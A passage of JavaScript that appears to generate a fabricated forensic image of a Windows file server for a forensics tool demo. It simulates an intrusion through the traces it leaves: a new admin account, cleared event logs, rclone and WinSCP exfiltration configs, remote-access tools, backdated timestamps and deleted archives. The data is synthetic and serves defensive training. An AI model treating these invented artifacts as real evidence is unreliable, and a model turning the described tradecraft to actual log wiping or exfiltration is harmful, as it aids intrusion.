        audit(4720, t, { TargetUserName: who, TargetDomainName: "FS01", TargetSid: sid(SIDS[who]), ...by(maker), PrivilegeList: "-", SamAccountName: who });
        audit(4732, t + 14, { MemberName: "-", MemberSid: sid(SIDS[who]), TargetUserName: "Administrators", TargetDomainName: "Builtin", TargetSid: sid("S-1-5-32-544"), ...by(maker), PrivilegeList: "-" });
        x.account(who, { made: stampOf(t), set: stampOf(t) });
      },
      // Everything before this is gone from the two logs, but for what the backup agent had copied.
      cleared(who, t) {
        const emptied = (channel, id, when, more) => event(channel, { id, t: when, provider: "Microsoft-Windows-Eventlog", level: 4, user: "LogFileCleared", xmlns: CLEARED, data: { SubjectUserSid: sid(sidOf(who)), SubjectUserName: who, SubjectDomainName: domainOf(who), ...more } });
        wiped = t;
        emptied("Security", 1102, t, { SubjectLogonId: hex64(0x8dcdc) }); emptied("System", 104, t + 3, { Channel: "System", BackupPath: "" });
      },
      // ---- what the registry keeps
      installed(name, version, publisher, t, folder, who) {
        (who ? x.user(who).keys : software)[(who ? "Software\\" : "") + WCV + "Uninstall\\" + name] = { t, values: { DisplayName: name, DisplayVersion: version, Publisher: publisher, InstallDate: stampOf(t).slice(0, 10).replaceAll("-", ""), InstallLocation: folder } };
      },
      typed(who, t, words) { x.user(who).keys[EXPLORER + "RunMRU"] = { t, values: { a: words + "\\1", MRUList: "a" } }; },
      typedPaths(who, paths, t) { x.user(who).keys[EXPLORER + "TypedPaths"] = { t, values: Object.fromEntries(paths.map((p, i) => ["url" + (i + 1), p])) }; },
      wentTo(who, machine, t, as) { x.user(who).keys["Software\\Microsoft\\Terminal Server Client\\Servers\\" + machine] = { t, values: as ? { UsernameHint: as } : {} }; },
      shared(who, share, t) { x.user(who).keys[EXPLORER + "MountPoints2\\" + share.replaceAll("\\", "#")] = { t }; },
      packed(who, archives, t) { x.user(who).keys["Software\\7-Zip\\Compression"] = { t, values: { ArcHistory: archives } }; },
      putty(who, name, { host, user, t }) { x.user(who).keys["Software\\SimonTatham\\PuTTY\\Sessions\\" + name] = { t, values: { HostName: host, UserName: user, PortNumber: 22, Protocol: "ssh" } }; },
      savedCopy(who, { host, user, t }) { x.user(who).keys[`Software\\Martin Prikryl\\WinSCP 2\\Sessions\\${user}@${host}`] = { t, values: { HostName: host, UserName: user } }; },
      usb(vendor, product, serial, { first, last, out: unplugged }) {
        const id = `USBSTOR\\Disk&Ven_${vendor}&Prod_${product}&Rev_1.00\\${serial}&0`, key = CS + "Enum\\" + id;
        devices.push({ t: first, id });
        if (!reg) return;
        system[key] = { t: last, values: { FriendlyName: `${vendor} ${product.replaceAll("_", " ")} USB Device` } };
        for (const [n, when] of [["0064", first], ["0066", last], ["0067", unplugged]]) system[`${key}\\Properties\\{83da6326-97a6-4088-9453-a1923f573b29}\\${n}`] = { values: { "": reg.usbTime(when) } };
      },
      // ---- the browser
      // One day of the web site's log, with these requests among the ordinary ones.
      served(day, requests, quiet) {
        if (!weblog) return;
        const name = `u_ex${stampOf(at(day, "00:00:00")).slice(2, 10).replaceAll("-", "")}.log`, line = lineOf(name);
        put(line.folder, name, weblog.iis({ day: stampOf(at(day, "00:00:00")).slice(0, 10), folder: "/Portal", site: "portal.example.com", quiet, seed: day, requests }));
      },
      web(who) { if (!webs.has(who)) webs.set(who, { visits: [], searches: [], downloads: [] }); return webs.get(who); },
      visit(who, t, url, title) { x.web(who).visits.push({ t, url, title }); },
      search(who, t, term) { const url = "https://search.example.com/?q=" + encodeURIComponent(term); x.web(who).searches.push({ t, term, url }); x.visit(who, t, url, term + " - Search"); },
      got(who, t, url, size, danger = 0, name = url.split("/").pop()) { x.web(who).downloads.push({ t, path: `C:\\${home(who)}\\Downloads\\${name}`, url, size, danger, end: t + 6 }); },
      // ---- what went out. SRUM has a row for each hour, so an amount is shared out by how much of the hour it had.
      sent(path, who, from, to, bytesOut, bytesIn) {
        for (let hour = Math.floor(from / 3600) * 3600; hour < to; hour += 3600) {
          const part = (Math.min(to, hour + 3600) - Math.max(from, hour)) / (to - from);
          usage.push({ t: hour + 3600, path: onDisk(path), sid: SIDS[who], sent: Math.round(bytesOut * part), received: Math.round(bytesIn * part) });
        }
      },
      // ---- small files, each where the listing has it
      history(who, lines) { typedIn.set(who, lines); },
      rclone(who, places) { if (text) put(lineOf("rclone.conf", home(who) + "\\.config\\rclone").folder, "rclone.conf", text.rclone(places)); },
      winscp(who, places) { if (text) put(lineOf("WinSCP.ini", roam(who)).folder, "WinSCP.ini", text.winscp(places)); },
      saved(who, name, settings) { if (text) put(lineOf(name, home(who) + "\\Documents").folder, name, text.rdp(settings)); },
      traces(name, said) { if (text) put(lineOf(name).folder, name, text.anydeskTrace(said)); },
      sessions(list) { if (text) put(lineOf("connection_trace.txt").folder, "connection_trace.txt", text.anydeskSessions(list)); },
    };

    // ---- an ordinary machine: people at work on weekdays, a backup every evening, updates every night
    const DAY = 86400, midnight = Math.floor(ends / DAY) * DAY, printer = seconds("2026-02-17 11:52:08"), agent = "C:\\Program Files\\Example Backup\\agent.exe";
    x.account(A, { made: BUILT, set: "2025-09-09 08:20:00", last: "2026-02-26 09:12:00", times: 212 });
    x.account("Guest", { made: BUILT, off: true }); x.account("DefaultAccount", { made: BUILT, off: true });
    x.account(B, { made: "2022-02-02 08:50:00", set: "2025-09-09 08:25:00", last: stampOf(midnight - DAY + 64800), times: 760 });
    for (let back = 13; back >= 1; back--) {
      const day = midnight - back * DAY, week = new Date(day * 1000).getUTCDay();
      event("System", { id: 7036, t: day + 14300, provider: SCM, level: 4, data: { param1: "Windows Update", param2: "running" } });
      x.fetched(day + 14350, "SYSTEM", "http://download.windowsupdate.com/c/update.cab", "WU Client Download");
      event(GUARD + "/Operational", { id: 2000, t: day + 14400 + between(0, 900), provider: GUARD, level: 4, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus", "Current security intelligence Version": `1.4${between(10, 40)}.${between(10, 900)}.0` } });
      for (let hour = 0; hour < 24; hour += 4) usage.push({ t: day + (hour + 1) * 3600, kind: "service", path: "wuauserv", sid: SIDS.SYSTEM, sent: between(1e4, 3e5), received: between(1e6, 4e7) });
      x.signIn(day + 64800, B, 4);
      event(TIMER + "/Operational", { id: 200, t: day + 64801, provider: TIMER, sid: SIDS.SYSTEM, data: { TaskName: "\\Backup nightly", ActionName: agent, TaskInstanceId: { type: "guid", value: `{${guid()}}` } } });
      usage.push({ t: day + 68400, path: onDisk(agent), sid: SIDS[B], sent: between(2e6, 6e6), received: between(1e5, 9e5) });
      if (week === 0 || week === 6) continue;
      for (const [who, address] of [[J, "10.0.0.21"], [S, "10.0.0.22"]]) {
        const start = day + 31500 + between(0, 1500);
        x.signIn(start, who, 2, "127.0.0.1", "FS01"); x.signIn(start + 600, who, 3, address); x.signIn(start + 14400 + between(0, 900), who, 7, "127.0.0.1", "FS01");
        x.visit(who, start + 300, "https://intranet.example.com/", "Staff intranet"); x.visit(who, start + 1500, "https://www.example.com/news", "News"); x.visit(who, start + 17000 + between(0, 3000), "https://suppliers.example.com/orders", "Supplier orders");
        for (let hour = 9; hour < 17; hour += 2) usage.push({ t: day + (hour + 1) * 3600, path: onDisk(placeOf("chrome.exe")), sid: SIDS[who], sent: between(4e5, 3e6), received: between(5e6, 8e7) });
        usage.push({ t: day + 43200, path: onDisk(placeOf("outlook.exe")), sid: SIDS[who], sent: between(3e5, 9e6), received: between(1e6, 3e7) });
      }
    }
    x.search(J, printer - 320, "office printer driver");
    x.got(J, printer - 240, "https://printers.example.com/driver/printer_driver_setup.exe", 46e6);
    x.service("ExamplePrinterMonitor", "\"C:\\Program Files\\Example Printer\\monitor.exe\"", printer + 20, J, 2, "Example Printer Monitor");
    for (const [name, version, publisher, when, folder] of [["Example Printer Driver", "4.1", "Example Printers Ltd", "2026-02-17 11:52:33", "Example Printer"], ["TeamViewer", "15.54", "TeamViewer", "2024-06-03 10:00:40", "TeamViewer"], ["7-Zip 24.07 (x64)", "24.07", "Igor Pavlov", "2024-07-01 10:00:00", "7-Zip"],
      ["Example Backup Agent", "8.2", "Example Software Ltd", "2024-02-02 17:50:00", "Example Backup"], ["Google Chrome", "145.0", "Google LLC", "2026-02-20 09:00:00", "Google\\Chrome\\Application"]]) x.installed(name, version, publisher, seconds(when), `C:\\Program Files\\${folder}\\`);
    for (const [on, off] of [["2025-11-12 10:02:00", "2025-11-12 10:44:00"], ["2026-01-14 14:10:00", "2026-01-14 14:35:00"], ["2026-02-20 15:30:00", "2026-02-20 15:41:00"]]) x.viewer.push({ id: "1002003004", name: "EXAMPLE-IT-SUPPORT", t: seconds(on), end: seconds(off), account: A, sort: "RemoteControl" });
    x.history(A, ["Get-Service", "Get-EventLog -LogName System -Newest 20", "Get-SmbShare", "ipconfig /all"]);
    x.history(B, ["Get-Volume", "Get-ScheduledTask -TaskName 'Backup nightly'"]);
    x.user(J).hand.push("excel.exe", "outlook.exe", "chrome.exe");
    chosen.left(x);

    // ---- shortcuts, and what the registry keeps of the same folders and files
    const target = (path) => (x.shares ? { target: "\\\\FS01\\" + path, share: "\\\\FS01\\" + path.split("\\")[0] } : { target: "C:\\Example Ltd\\" + path });
    const walk = (path) => { const [top, ...rest] = path.split("\\"); return x.shares ? ["Network", "\\\\FS01\\" + top, ...rest] : ["This PC", "C:\\", "Example Ltd", top, ...rest]; };
    const jump = [], bags = new Map(), documents = new Map(), of = (map, who) => map.get(who) || map.set(who, []).get(who);
    for (const r of all) {
      if (!r.name.endsWith(".lnk")) continue;
      const name = r.name.slice(0, -4), t = seconds(r.created), folder = SHARED[name], who = r.folder.endsWith("\\Recent") ? r.folder.split("\\")[1] : "";
      let to;
      if (!who) to = startup.get(r.name) && { created: t - 60, modified: t - 60, accessed: t, size: 53e5, ...startup.get(r.name) };
      else if (folder) to = { ...target(folder + "\\"), created: built, modified: t, accessed: t };
      else if (name === "Removable Disk (E)") to = { target: "E:\\", ...STICK };
      else {
        const doc = (byName.get(name.toLowerCase()) || []).find((o) => o.folder.startsWith("Example Ltd\\")), path = doc ? doc.folder.slice(12) + "\\" + name : name.startsWith("passwords") ? "IT\\Admin\\" + name : "";
        to = { ...(path ? target(path) : { target: `C:\\${home(who)}\\Documents\\${name}.docx` }), size: doc ? Math.round(doc.bytes) : 31e3, created: doc ? seconds(doc.created) : t - 9e5, modified: doc ? seconds(doc.changed) : t - 9e5, accessed: t };
        if (path) jump.push({ ...to, who, path: to.target, t, count: 1, machine: "fs01" });
      }
      if (to && links) put(r.folder, r.name, links.shortcut({ machine: "fs01", ...to }));
      if (!who || r.created < "2026-03-01") continue;
      if (folder) of(bags, who).push({ items: walk(folder), t });
      of(documents, who).push([t, name]);
    }
    for (const [items, t] of x.away) of(bags, x.actor).push({ items, t });
    if (links) for (const r of byName.get(RECENT_LIST.toLowerCase()) || []) {
      const away = x.opened.map((e) => ({ ...STICK, machine: "fs01", size: 48200, count: 1, created: e.t - 9e5, modified: e.t - 9e5, ...e }));
      put(r.folder, r.name, links.jumpList({ entries: [...jump.filter((e) => e.who === r.folder.split("\\")[1]), ...away].filter((e) => e.t <= seconds(r.changed)).sort((a, b) => b.t - a.t) }));
    }

    // ---- registry hives
    if (reg) {
      const config = SYS + "\\config", host = "%SystemRoot%\\System32\\svchost.exe -k ";
      const always = [["Spooler", "%SystemRoot%\\System32\\spoolsv.exe", built, 2, "Print Spooler"], ["W32Time", host + "LocalService", built, 3, "Windows Time"], ["wuauserv", host + "netsvcs -p", built, 3, "Windows Update"], ["LanmanServer", host + "netsvcs -p", built, 2, "Server"], ["W3SVC", host + "iissvcs", built, 2, "World Wide Web Publishing Service"],
        ["WinDefend", "\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26010.5-0\\MsMpEng.exe\"", built, 2, "Microsoft Defender Antivirus Service"], ["MSSQLSERVER", "\"C:\\Program Files\\Microsoft SQL Server\\MSSQL15.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe\" -sMSSQLSERVER", built, 2, "SQL Server"],
        ["ExampleBackup", `"${agent}" --service`, seconds("2024-02-02 17:50:00"), 2, "Example Backup Agent"], ["TeamViewer", "\"C:\\Program Files\\TeamViewer\\TeamViewer_Service.exe\"", seconds("2024-06-03 10:00:40"), 2, "TeamViewer"]];
      for (const [name, image, t, start, shown] of [...always, ...services]) system[SVC + name] = { t, values: { ImagePath: reg.expand(image), Start: start, Type: 0x10, ObjectName: "LocalSystem", ...(shown ? { DisplayName: shown } : {}) } };
      Object.assign(system, {
        Select: { values: { Current: 1, Default: 1, LastKnownGood: 1 } },
        [CS + "Control\\ComputerName\\ComputerName"]: { values: { ComputerName: "FS01" } },
        [CS + "Control\\TimeZoneInformation"]: { values: { TimeZoneKeyName: "UTC", Bias: 0, ActiveTimeBias: 0 } },
        [CS + "Control\\Windows"]: { values: { ShutdownTime: reg.fileTime(seconds("2026-03-01 06:58:00")) } },
        [CS + "Control\\Terminal Server"]: { values: { fDenyTSConnections: 0 } },
        [CS + "Control\\Terminal Server\\WinStations\\RDP-Tcp"]: { values: { PortNumber: 3389 } },
        [SVC + "bam"]: { t: built, values: { ImagePath: reg.expand("system32\\drivers\\bam.sys"), Start: 1, Type: 1 } },
      });
      // BAM: the last run of each program that ran in March, under the account that ran it.
      const own = { "psexesvc.exe": "SYSTEM", "ateraagent.exe": "SYSTEM", "screenconnect.clientservice.exe": "SYSTEM", "chrome.exe": J, "excel.exe": J, "outlook.exe": J, "winscp.exe": x.actor === J ? A : x.actor };
      for (const [exe, { last }] of runs) {
        if (last < seconds("2026-03-01 00:00:00")) continue;
        const key = SVC + "bam\\State\\UserSettings\\" + SIDS[own[exe] || x.actor];
        (system[key] = system[key] || { values: { Version: 1, SequenceNumber: 9 } }).values[onDisk(placeOf(exe))] = reg.bam(last);
      }
      put(config, "SYSTEM", reg.hive({ keys: system, t: built }));

      const run = software[WCV + "Run"] || { t: built, values: {} };
      software[WCV + "Run"] = { t: run.t, values: { SecurityHealth: reg.expand("%windir%\\system32\\SecurityHealthSystray.exe"), ...run.values } };
      software[CV] = { values: { ProductName: "Windows Server 2019 Standard", CurrentBuildNumber: "17763", CurrentBuild: "17763", UBR: 6893, InstallDate: built, RegisteredOwner: "Example Ltd", CurrentVersion: "6.3" } };
      for (const who of new Set([J, S, A, B, ...(x.actor === "SYSTEM" ? [] : [x.actor])])) software[`${CV}\\ProfileList\\${SIDS[who]}`] = { values: { ProfileImagePath: reg.expand("C:\\Users\\" + who) } };
      put(config, "SOFTWARE", reg.hive({ keys: software, t: built }));
      sam["SAM\\Domains\\Account"] = { values: { V: reg.samMachine(...MACHINE) } };
      put(config, "SAM", reg.hive({ keys: sam, t: built }));

      for (const [who, { hand, keys }] of users) {
        const t = seconds(lineOf("NTUSER.DAT", home(who)).created), started = {}, names = of(documents, who).sort((a, b) => b[0] - a[0]);
        for (const exe of hand) {
          const run = runs.get(exe) || { first: 0, last: seconds(fileOf(exe).created) + 30 };
          started[reg.rot13(placeOf(exe))] = reg.userAssist({ count: run.first && run.last > run.first ? 3 : 1, focus: 4, focusMs: 180000, last: run.last });
        }
        const all = { "Control Panel\\Desktop": { values: { WallPaper: "C:\\Windows\\web\\wallpaper\\Windows\\img0.jpg" } }, ...keys, [EXPLORER + "UserAssist\\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\\Count"]: { values: { Version: 5, ...started } } };
        if (names.length) all[EXPLORER + "RecentDocs"] = { t: names[0][0], values: { MRUListEx: reg.mruList(names.map((_, i) => i)), ...Object.fromEntries(names.map(([, name], i) => [i, reg.recentDoc(name)])) } };
        put(home(who), "NTUSER.DAT", reg.hive({ keys: all, t }));
        const seen = bags.get(who) || [{ items: ["This PC", "C:\\", "Example Ltd", "Projects"], t: seconds("2026-02-24 10:20:00") }];
        put(local(who) + "\\Microsoft\\Windows", "UsrClass.dat", reg.hive({ keys: { ".txt": { values: { "": "txtfile" } }, ...reg.bag(seen.sort((a, b) => a.t - b.t)) }, t }));
      }

      // Amcache: the programs that arrived in the break-in, and when Windows first noted each.
      const noted = {};
      for (const r of all) {
        if (!r.name.endsWith(".exe") || r.created < "2026-03-01" || r.lost) continue;
        const run = runs.get(r.name.toLowerCase()), t = Math.max(run ? run.first : 0, seconds(r.created)) + 40;
        noted[`Root\\InventoryApplicationFile\\${r.name.toLowerCase()}|${hex(16).toLowerCase()}`] = { t, values: { LowerCaseLongPath: `c:\\${r.folder}\\${r.name}`.toLowerCase(), Name: r.name, FileId: "0000" + hex(40).toLowerCase(), Size: Math.round(r.bytes) } };
      }
      put(W + "\\appcompat\\Programs", "Amcache.hve", reg.hive({ keys: { "Root\\InventoryApplicationFile": {}, ...noted }, name: "{11517B7C-E79D-4e20-961B-75A811715ADD}", t: built }));
    }

    // ---- event logs. One that was emptied starts again there; the backup agent's copy stops when it was made.
    if (evtx) for (const [channel, events] of logs) {
      const name = channel.replace("/", "%4") + ".evtx", write = (folder, some) => put(folder, name, evtx.log({ channel, computer: "FS01.example.com", events: some }));
      events.sort((a, b) => a.t - b.t);
      if (!wiped || (channel !== "Security" && channel !== "System")) { write(LOGS, events); continue; }
      const copy = lineOf(name, PD + "\\Example Backup\\Logs");
      write(LOGS, events.filter((e) => e.t >= wiped));
      write(copy.folder, events.filter((e) => e.t <= seconds(copy.changed)));
    }

    // ---- tasks that were always there, PowerShell histories, browsers, the tools' own logs
    if (links) {
      for (const [name, command, args, author, runAs, trigger] of [["GoogleUpdateTaskMachineCore", "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe", "/c", "", "SYSTEM", "daily"], ["MicrosoftEdgeUpdateTaskMachineUA", "C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe", "/ua", "", "SYSTEM", "daily"],
        ["Adobe Acrobat Update Task", "C:\\Program Files (x86)\\Common Files\\Adobe\\ARM\\1.0\\AdobeARM.exe", "", "", "SYSTEM", "daily"], ["Backup nightly", agent, "--run nightly", account(A), account(B), { kind: "daily", at: seconds("2024-02-03 18:00:00") }]])
        put(TASKS, name, links.task({ name, date: seconds(lineOf(name, TASKS).created), author, command, args, runAs, trigger }));
      for (const [who, lines] of typedIn) put(lineOf("ConsoleHost_history.txt", roam(who) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine").folder, "ConsoleHost_history.txt", lines.join("\r\n") + "\r\n");
    }
    const inOrder = (list) => list.sort((a, b) => a.t - b.t);
    // What Trawl's own collector adds: a note of itself, and its check of what is still set to run.
    const cell = (v) => (/[",]/.test(v) ? '"' + v.replaceAll('"', '""') + '"' : v);
    const own = (name, content) => out.push({ file: new File([content], name.split("/").pop()), path: name });
    own("collection.json", JSON.stringify({ tool: "trawl-collect", version: "made up", startedUtc: stampOf(ends).replace(" ", "T") + "Z", elevated: true, files: [], looked: [], notCollected: [], errors: [], notes: [] }));
    own("Live/persistence.csv", [["Rank", "Kind", "Name", "Runs", "Where", "Account", "SetUpUtc", "Signed", "Running", "Why", "TurnOff"], ...still.sort((a, b) => (a[0] === "first" ? 0 : 1) - (b[0] === "first" ? 0 : 1) || (a[6] < b[6] ? -1 : 1))].map((r) => r.map(cell).join(",")).join("\r\n") + "\r\n");
    if (browser) for (const [who, web] of webs) put(local(who) + "\\Google\\Chrome\\User Data\\Default", "History", browser.chrome({ visits: inOrder(web.visits), searches: inOrder(web.searches), downloads: inOrder(web.downloads) }));
    if (text) {
      put("Program Files\\TeamViewer", "Connections_incoming.txt", text.teamviewerIn(inOrder(x.viewer)));
      put(W + "\\INF", "setupapi.dev.log", text.setupLog(inOrder([{ t: printer, id: "USBPRINT\\ExamplePrinter\\7&1a2b3c4d&0&USB001" }, ...devices])));
    }
    // SRUM is written over a small database made beforehand. If that has no room for these rows it says so, and the rest still stands.
    if (srum) try {
      put(SYS + "\\sru", "SRUDB.dat", srum.database({ usage: inOrder(usage), connections: [{ t: ends, start: seconds("2026-03-01 07:01:00") }] }));
    } catch (e) { console.warn("The demo's SRUM database could not be written.", e); }
    // User Access Logging goes back to the start of the year, far longer than the event logs: the staff on every
    // working day, each from their own machine, and that machine's own account beside them.
    if (srum && srum.ual) try {
      for (const [who, address, machine] of [[J, "10.0.0.21", "WS21$"], [S, "10.0.0.22", "WS22$"]]) for (let back = 76; back > 13; back--) {
        const t = midnight - back * DAY + 31500 + (back * 97) % 1500, week = new Date(t * 1000).getUTCDay();
        if (week === 0 || week === 6 || stampOf(t) < "2026-01-02") continue;
        reached(account(who), address, t + 600); reached("EXAMPLE\\" + machine, address, t, 2);
      }
      for (const back of [61, 40, 33, 12, 5]) reached(account(A), "10.0.0.15", midnight - back * DAY + 36000 + back * 60, 3);
      const clients = [...reach.values()].sort((a, b) => a.last - b.last);
      put(SYS + "\\LogFiles\\Sum", "Current.mdb", srum.ual({ clients, dns: [["10.0.0.15", "ws15"], ["10.0.0.21", "ws21"], ["10.0.0.22", "ws22"], ["10.0.0.31", "ws01"]]
        .filter(([address]) => clients.some((c) => c.address === address)).map(([address, host]) => ({ address, host: host + ".example.com" })) }));
      put(SYS + "\\LogFiles\\Sum", "SystemIdentity.mdb", srum.identity({ roles: ["File Server", "Web Server", "Print and Document Services"], system: [{ t: BUILT, host: "FS01", domain: "example.com" }] }));
    } catch (e) { console.warn("The demo's User Access Logging databases could not be written.", e); }
    return out;
  }

  function collection(id) {
    const kept = { rows: [], lost: 0 }, { name, text } = listing(id, kept), { dir, chosen } = kept;
    const VOLUME = "\\VOLUME{01dc5f0a1b2c3d4e-6a7b8c9d}\\", ends = `2026-03-${two(Math.min(28, Number(chosen.days.match(/(\d+) Mar/g).pop().split(" ")[0]) + 1))} 23:59:59`;

    // The change journal: a record for each change to a name, oldest first. A change is written as it happens
    // and again when the file is closed.
    const changes = [];
    let usn = 4096;
    const change = (when, up, number, label, reason) => {
      const size = (60 + label.length * 2 + 7) & ~7, w = bytes(size);
      w.u32(0, size); w.u16(4, 2); w.u32(8, number); w.u16(14, 1); w.u32(16, up); w.u16(22, up === 5 ? 5 : 1); w.u64(24, usn += size); w.u64(32, fileTime(when));
      w.u32(40, reason); w.u32(52, 0x20); w.u16(56, label.length * 2); w.u16(58, 60); w.text(60, label);
      changes.push([seconds(when), changes.length, w.b]);
    };
    const made = (when, up, number, label) => { change(when, up, number, label, MADE); change(when, up, number, label, MADE | WROTE | CLOSE); };
    const later = (when, by) => stampOf(seconds(when) + by);
    let renamed = false;
    for (const r of kept.rows) {
      const from = r.flag === "back" && r.born ? r.born : r.created;
      if (from >= "2026-03-01" && from <= ends) {
        // An archive is written under another name and renamed when it is finished.
        if (!renamed && /\.(7z|rar|zip)$/.test(r.name)) {
          renamed = true;
          made(from, r.up, r.entry, r.name + ".tmp");
          change(later(from, 40), r.up, r.entry, r.name + ".tmp", OLD);
          change(later(from, 40), r.up, r.entry, r.name, NEW);
          change(later(from, 40), r.up, r.entry, r.name, NEW | CLOSE);
        } else made(from, r.up, r.entry, r.name);
        // A created time that was set back leaves its own record.
        if (r.flag === "back") change(later(from, 2), r.up, r.entry, r.name, TIMES | CLOSE);
      }
      if (r.changed > from && r.changed >= "2026-03-01" && r.changed <= ends) change(r.changed, r.up, r.entry, r.name, WROTE | CLOSE);
      if (r.flag === "gone" && r.changed >= "2026-03-01" && r.changed <= ends) change(later(r.changed, 60 * between(8, 30)), r.up, r.entry, r.name, GONE | CLOSE);
    }
    // What a machine does by itself all day.
    const temp = dir("Windows\\Temp"), fetch = dir("Windows\\Prefetch"), logs = dir("Windows\\System32\\winevt\\Logs");
    let spare = 900000;
    for (let t = seconds("2026-03-01 00:00:00"); t < seconds(ends); t += 3600) {
      for (let i = between(1, 4); i > 0; i--) {
        const when = stampOf(t + between(0, 3500)), label = `TMP${hex(6)}.tmp`, number = spare++;
        made(when, temp, number, label);
        change(later(when, between(1, 50)), temp, number, label, GONE | CLOSE);
      }
      change(stampOf(t + between(0, 3500)), fetch, 880000 + between(0, 40), `SVCHOST.EXE-${["6F2D4A10", "A3C81B77", "0E5B9C24"][between(0, 2)]}.pf`, WROTE | CLOSE);
      if (t % 10800 === 0) change(stampOf(t + between(0, 3500)), logs, 870001, "Security.evtx", WROTE | CLOSE);
    }
    changes.sort((x, y) => x[0] - y[0] || x[1] - y[1]);
    // Most of a real journal is empty and reads as zeros: 64 KB of that first.
    const journal = new File([new Uint8Array(65536), ...changes.map((c) => c[2])], "$J");

    // Prefetch: one file for each program that ran, with how often and its last eight runs.
    const out = [{ file: new File([text()], name, { type: "text/csv" }), path: name }, { file: journal, path: "C/$Extend/$J" }];
    const others = kept.rows.filter((r) => r.folder !== PF);
    for (const r of kept.rows.filter((x) => x.folder === PF && x.name.endsWith(".pf") && !x.lost)) {
      const cut = r.name.lastIndexOf("-"), exe = r.name.slice(0, cut), id8 = r.name.slice(cut + 1, -3);
      const first = seconds(r.created), last = seconds(r.changed), count = last > first ? between(2, 14) : 1, runs = Math.min(8, count);
      const own = others.find((o) => o.name.toUpperCase() === exe), home = (own ? own.folder : PLACES[exe.toLowerCase()] || SYS).toUpperCase();
      // Its own file, what every program loads, and whatever else sits beside it.
      const names = [VOLUME + home + "\\" + exe, ...["NTDLL.DLL", "KERNEL32.DLL", "KERNELBASE.DLL"].map((dll) => VOLUME + "WINDOWS\\SYSTEM32\\" + dll),
        ...(own ? others.filter((o) => o.folder === own.folder && o !== own).slice(0, 6).map((o) => VOLUME + home + "\\" + o.name.toUpperCase()) : [])];
      const strings = names.join("\0") + "\0", w = bytes(296 + strings.length * 2);
      w.u32(0, 30); w.u32(4, 0x41434353); w.u32(8, 0x11); w.u32(12, w.b.length); w.text(16, exe.slice(0, 29)); w.u32(76, parseInt(id8, 16) || 0);
      w.u32(84, 296); w.u32(92, 296); w.u32(100, 296); w.u32(104, strings.length * 2); w.u32(108, w.b.length);
      for (let i = 0; i < runs; i++) w.u64(128 + i * 8, (Math.round(last - (runs > 1 ? (last - first) * i / (runs - 1) : 0)) + 11644473600) * 1e7);
      w.u32(200, count);
      w.text(296, strings);
      out.push({ file: new File([w.b], r.name), path: "C/Windows/Prefetch/" + r.name });
    }
    // Recycle Bin: what each deleted file was, when it went and where from.
    const WAS = { "7z": "C:\\Users\\Public\\Documents\\finance_export.7z", rar: "C:\\ProgramData\\staff_files.rar", exe: "C:\\Users\\Public\\rclone.exe" };
    for (const r of kept.rows.filter((x) => x.folder.startsWith("$Recycle.Bin\\") && x.name.startsWith("$I"))) {
      const ext = r.name.slice(r.name.lastIndexOf(".") + 1), path = WAS[ext] || "C:\\Users\\Public\\old." + ext, w = bytes(28 + (path.length + 1) * 2);
      w.u32(0, 2); w.u64(8, between(2e5, 4e8)); w.u64(16, fileTime(r.created)); w.u32(24, path.length + 1); w.text(28, path);
      out.push({ file: new File([w.b], r.name), path: `C/${r.folder.replaceAll("\\", "/")}/${r.name}` });
    }
    // And what the registry, the event logs, SRUM and the rest say of the same days.
    out.push(...records(kept));
    return out;
  }
  return { cells: [...cells.values()], stories: STORIES.map(({ id, title, days, line, steps }) => ({ id, title, days, line, steps })), file, collection };
})();
